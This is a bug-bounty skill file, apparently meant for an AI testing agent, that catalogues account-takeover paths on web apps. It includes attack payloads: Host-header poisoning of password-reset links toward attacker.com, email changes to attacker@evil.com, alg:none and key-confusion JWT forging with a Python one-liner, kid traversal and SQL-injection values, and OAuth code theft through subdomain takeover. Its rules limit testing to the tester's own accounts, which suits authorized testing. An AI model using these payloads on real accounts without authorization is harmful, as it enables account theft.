---
name: hunt-ato
description: "Hunt account takeover taxonomy — 9 distinct paths to ATO, plus chains. Paths: (1) password reset flaws (host-header injection redirects token, predictable/numeric token, Referer leak, no-expiry/reuse), (2) email change without re-auth, (3) OAuth account-link CSRF, (4) MFA bypass (per hunt-mfa-bypass), (5) session fixation, (6) JWT manipulation (forge token to another identity; crypto details → hunt-jwt-crypto), (7) password change without step-up (chain with login timing/length oracle), (8) social-recovery / security-question weakness (read the documented policy, no answer guessing), (9) SSO subdomain takeover at OAuth redirect_uri. Chains: cookie theft + password oracle + no step-up = persistent ATO; lax redirect_uri = auth-code theft; dangling-CNAME takeover at redirect_uri = ATO. Validate: demonstrate real takeover of test account B from attacker A's session; confirm token-leak steps without OOB (read the reset mail in our own victim inbox; marker host, see hunt-identity-tenancy B12). Use when hunting ATO chains, testing password reset / email change / MFA / OAuth / session / JWT, or chaining primitives toward Critical."
sources: hackerone_public, public_research
report_count: 7
---

> Adapted from `hunt-ato` in Claude-BugHunter (Sachin Sharma / elementalsouls, https://github.com/elementalsouls/Claude-BugHunter), licensed CC BY 4.0. Changes: commands and procedures rewritten to this repository's operating rules (no scanners, no brute force, no third-party callback services, own accounts only); program-specific references removed; header added. See NOTICE.

## 13. ATO — ACCOUNT TAKEOVER TAXONOMY
> 9 distinct paths. ATO is a destination class, not a single bug — each path below is a primitive that becomes Critical only when you demonstrate takeover of a SECOND account (test account B) you do not control, from attacker A's session/IP/device. A path that only locks you out of your own account, or only works when you already hold the victim's password AND session, is not a standalone ATO.

### Path 1: Password Reset Poisoning (Host-Header)
```bash
POST /forgot-password HTTP/1.1
Host: attacker.com                 # primary Host swap
# OR keep real Host and add one of:
X-Forwarded-Host: attacker.com
X-Host: attacker.com
X-Forwarded-Server: attacker.com
# OR dual-Host smuggling:  Host: target.com\r\nHost: attacker.com

email=victimB@company.com
```
The reset mailer builds the link from the request Host header → link points to `attacker.com/reset?token=XXXX`. **Confirmation without OOB (no third-party services such as Collaborator or interactsh):** set the header to a unique `.invalid` marker host, trigger the reset for our own victim account B, and read B's real reset email: if the link points at the marker host with the token, that is the proof (see hunt-identity-tenancy B12).
**False-positive killer:** many apps put `attacker.com` in the email but the actual link domain is server-pinned — read the email, do not infer from the reflected header.

### Path 2: Reset Token in Referer / Open-Redirect Leak
```
GET /reset-password?token=ABC123
→ page loads third-party resource: <script src="https://analytics.com/t.js">
→ browser sends  Referer: https://target.com/reset-password?token=ABC123
→ token exfiltrated to every off-origin host the page calls
```
Also test reset pages that 302 to an open redirect carrying the token in the URL. **Proof:** capture the outbound request in the Network tab (only hosts we own; no third-party OOB services) showing the full token in the Referer. Mitigated by `Referrer-Policy: no-referrer` + tokens in POST body — note their absence.

### Path 3: Predictable / Weak Reset Tokens
```
# Never guess codes (no ffuf/wordlist/sequence runs against a verify endpoint).
# time-based tokens: request 5 tokens for our own account B, diff them offline —
# md5(timestamp)/sequential int = predictable. Predict the 6th, then use it ONCE.
# short numeric codes: read the documented lockout/rate policy; measure it with
# at most limit+2 wrong codes on our own account B (hunt-business-logic 2-request trust proof).
```
**Discipline:** request the victim-B token yourself (you own B) and confirm predictability offline from samples; the proof is one correct prediction used once. For short codes with no lockout, report only where the program accepts missing-rate-limit reports, with the computed guess space at the measured rate (computed, never demonstrated). A rate-limit-only finding on `/forgot-password` is routinely rejected — the impact is token guessing, not request flooding.

### Path 4: Token No-Expiry / Reuse / Cross-Account
```
Expiry:  request token → wait 2h → still valid? = bug
Reuse:   use token once → use again → still valid? = bug
Multi:   request token#1, then token#2 → is token#1 still valid? (should be invalidated)
Cross:   does B's token reset A's password if you swap the userid/email param? = IDOR-in-reset
```

### Path 5: Email Change Without Re-Auth
```bash
PUT /api/user/email HTTP/1.1
Cookie: session=ATTACKER_A_SESSION
{"new_email":"attacker@evil.com"}     # no current_password, no OTP, no email-confirm
```
If the change takes effect with no current-password challenge and no confirm-link to the OLD address, trigger password reset → reset lands at attacker mailbox → ATO. The strongest variant skips even the new-address confirmation. Branded pattern: account-link / email-change → ATO via missing re-auth.

### Path 6: JWT Manipulation
```bash
# (a) alg:none — strip the signature, set header alg to none
python3 -c "import jwt; print(jwt.encode({'sub':'victimB','role':'admin'}, key='', algorithm='none'))"
# send: header {"alg":"none","typ":"JWT"}, payload {"sub":"victimB"}, empty signature
#
# (b) RS256 -> HS256 key confusion: re-sign with the server's PUBLIC key as the HMAC secret
curl -s https://target.com/.well-known/jwks.json   # or /oauth/.well-known/...  grab the RSA pub key
# convert JWK -> PEM, then sign HS256 using that PEM bytes as the secret -> server verifies it
#
# (c) weak HMAC secret: known-default check only, offline (hunt-jwt-crypto); no cracking
#
# (d) kid injection: kid=../../../dev/null (empty key) or kid=' UNION SELECT 'secret -- (SQL-backed kid)
```
**Verified grounding for this class:** [CVE-2015-9235](https://nvd.nist.gov/vuln/detail/CVE-2015-9235) (node `jsonwebtoken` <4.2.2 — alg confusion / none bypass), [CVE-2016-10555](https://nvd.nist.gov/vuln/detail/CVE-2016-10555) (`jwt-simple` RS256→HS256). **Validate:** forged token must reach a privileged endpoint as victim B (e.g. `GET /api/admin` or `/api/users/B`) — decoding/forging is not impact; an authorized action under B's identity is. If the server ignores the forged `sub` and keys off the session cookie, the JWT is not the trust boundary — no finding.

### Path 7: Password Change Without Step-Up + Login Oracle
```bash
# (a) password-change endpoint accepts a new password with no current-password / no MFA challenge:
POST /api/account/password
Cookie: session=STOLEN_B_COOKIE        # from XSS, session-fixation, or token leak
{"new_password":"Pwned#2026"}          # no "current_password" field
#
# (b) login oracle: prove it exists, never use it to guess. On our OWN account B send
# the correct password once and one wrong password once (repeat each once); a stable
# timing or length gap is the oracle. No candidate lists, no credential guessing.
# Report the oracle only where the program accepts it, impact argued, not demonstrated.
```
A no-step-up password-change endpoint is the **persistence multiplier**: cookie theft (transient) + this = attacker sets a new password from the stolen cookie → owns B from any device/IP, victim locked out. **False-positive check:** confirm there is genuinely no current-password / MFA gate — many APIs accept the field as optional but still 403 server-side; replay without the field and read the actual state change (try logging in with the new password from a clean browser).

### Path 8: Social-Recovery / Security-Question Abuse
```
# No answer guessing (no wordlists, no ffuf). Test the logic instead, on our own account B:
# - answers returned/echoed in /api/me or recovery page source (client-side check)
# - answer check skippable (step skip, empty answer, answer for question X accepted for Y)
# - read the documented lockout policy; measure it with at most limit+2 wrong answers on B
```
Weak or unthrottled answers alone: report only where the program accepts it, with the policy quote and the computed guess space. Never research real people's answers. **Validate** a logic bypass by completing the recovery flow end-to-end into a session on our own account B.

### Path 9: SSO Subdomain Takeover at OAuth redirect_uri
```bash
# (a) enumerate accepted redirect_uri patterns — does the provider accept *.target.com subdomains?
GET /oauth/authorize?client_id=...&redirect_uri=https://anything.target.com/cb&response_type=code
# (b) find a dangling subdomain (CNAME -> deprovisioned Heroku/S3/Azure/GH-Pages) via hunt-integrations §5:
dig +short staging.target.com    # CNAME -> nonexistent-app.herokuapp.com  (NXDOMAIN on the target)
# (c) claim that host on the cloud provider, serve a callback that logs the ?code=
# (d) send victim B the crafted authorize URL -> their code/token lands on your claimed subdomain
```
**Confirmation (in band, no OOB service):** the auth `code` (or implicit `access_token`) must actually arrive at the host you claimed — show it arriving at a host we legitimately own (e.g. an in-scope object we control, or our own IdP/redirect target in the browser via playwright) and exchange it for B's token. A redirect_uri that merely *reflects* an off-origin value but bounces the code through a server-pinned exchange is not exploitable. Decode any error body as JSON, not substring — `AADSTS50076` / claims-challenge responses contain a literal `access_token` substring inside the claims field that is NOT a usable token.

### Path 10: Pre-Account / Unverified-Account Takeover
The victim's account exists in a pending/unverified state (invite not accepted, signup email never confirmed, or no email on file). Claim it first: register or attach your controlled email to that identity, then let the victim complete SSO/OTP login and inherit the attacker-seeded state — or trigger a reset once your email is attached. Test invite/pending flows and any endpoint that writes an email to an account lacking a confirmed one; confirm the victim, after signing in, lands in the account you seeded. High impact, no token interaction. Disclosed: reports/1679734, reports/394329.

### Path 11: Passwordless / Magic-Link Abuse by Identifier
A passwordless-signup / magic-login / OTP-login endpoint that sets or resets a password (or issues a session) given only an enumerable identifier (phone/email), with no token step. Probe `*passwordless*`, `*magic*`, `*/otp-login`, `*/signup`: does supplying only a phone/email set the password or return a session for that identity? Never enumerate identifiers; arbitrary-account reach is argued from the logic. Validate by taking our own test account B via its number alone. Disclosed: reports/143717.

### CSRF on takeover-relevant actions

- **Precondition:** a state-changing request that leads to takeover (email, password, MFA, linked login, API key) and relies on cookies.
- **Test, one request each, on our own account B:** drop the anti-CSRF token; send A's token with B's session; switch to `GET` or a method-override parameter; send the JSON body as `text/plain`. Check the cookie's `SameSite` value first.
- **Proof:** a page on another origin, opened in B's browser, changes B's setting (read-back). A replay with a tool alone is not proof.
- **Control:** the same page with the cookie set to `Lax`/`Strict` behaviour, or the request with a required header, has no effect.
- **Stop:** after one working action. Rule fit OK. Often rated Medium and often duplicated.

### ATO Severity Gate
- **Critical** — zero/low victim interaction: Host-header reset poisoning, JWT forgery to victim endpoint, lax-redirect_uri auth-code theft, IDOR-driven email change → reset.
- **High** — one email click OR a pre-existing session/cookie required (Referer leak, no-step-up password change behind cookie theft).
- **Medium** — requires phishing + active user interaction (OAuth-link CSRF needing the victim to click + be logged in).
- **Low** — attacker must be MitM, or only self-account impact.

---

## Related Skills & Chains

- **`hunt-idor`** — The most reliable ATO primitive that needs no email control and no race. Chain primitive: `PATCH /api/users/{victimB_uid}` with attacker-A session + victim UID + `{"email":"attacker@evil.com"}` → trigger password reset → reset email arrives at attacker → full ATO, zero victim interaction (Path 5 + IDOR = Critical).
- **`hunt-mfa-bypass`** — Path 7 is only Critical if it also bypasses MFA. Chain primitive: password-change endpoint accepts a new password with no current-password challenge AND no MFA step-up → cookie theft (XSS / token leak) → set new password from the stolen cookie → MFA-less ATO from any IP/device. (A login oracle is reported as an argued impact, never used to guess.)
- **`hunt-oauth`** — Path 9 lives here. Chain primitive: `redirect_uri` validation accepts subdomain match (`*.target.com`) + recon reveals a dangling CNAME on `staging.target.com` → claim it on Heroku/S3 → host an OAuth callback → victim clicks the crafted authorize URL → code lands on the attacker subdomain → exchange for token → ATO. Always JSON-parse OAuth error bodies; never substring-match `access_token`.
- **`hunt-api-misconfig`** — Path 6 (JWT) detail lives here too: alg:none, RS256→HS256 key confusion (sign with the JWKS public key as the HMAC secret), `kid` path-traversal / SQLi. Weak secrets: known-default check only (hunt-jwt-crypto), never cracking. Load it together with this skill for the JWK→PEM conversion mechanics.
- **`offensive-osint`** — Path 8 context only: security-question answers are often public, which is the impact argument in a report. Never research real people; test only our own account B.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on an ATO that needs the victim to click a link AND enter credentials AND pass CAPTCHA. The reproducibility step (10-minute fresh-browser walkthrough taking over test account B from attacker A's session) separates Critical-paid from Self-XSS-tier rejected.
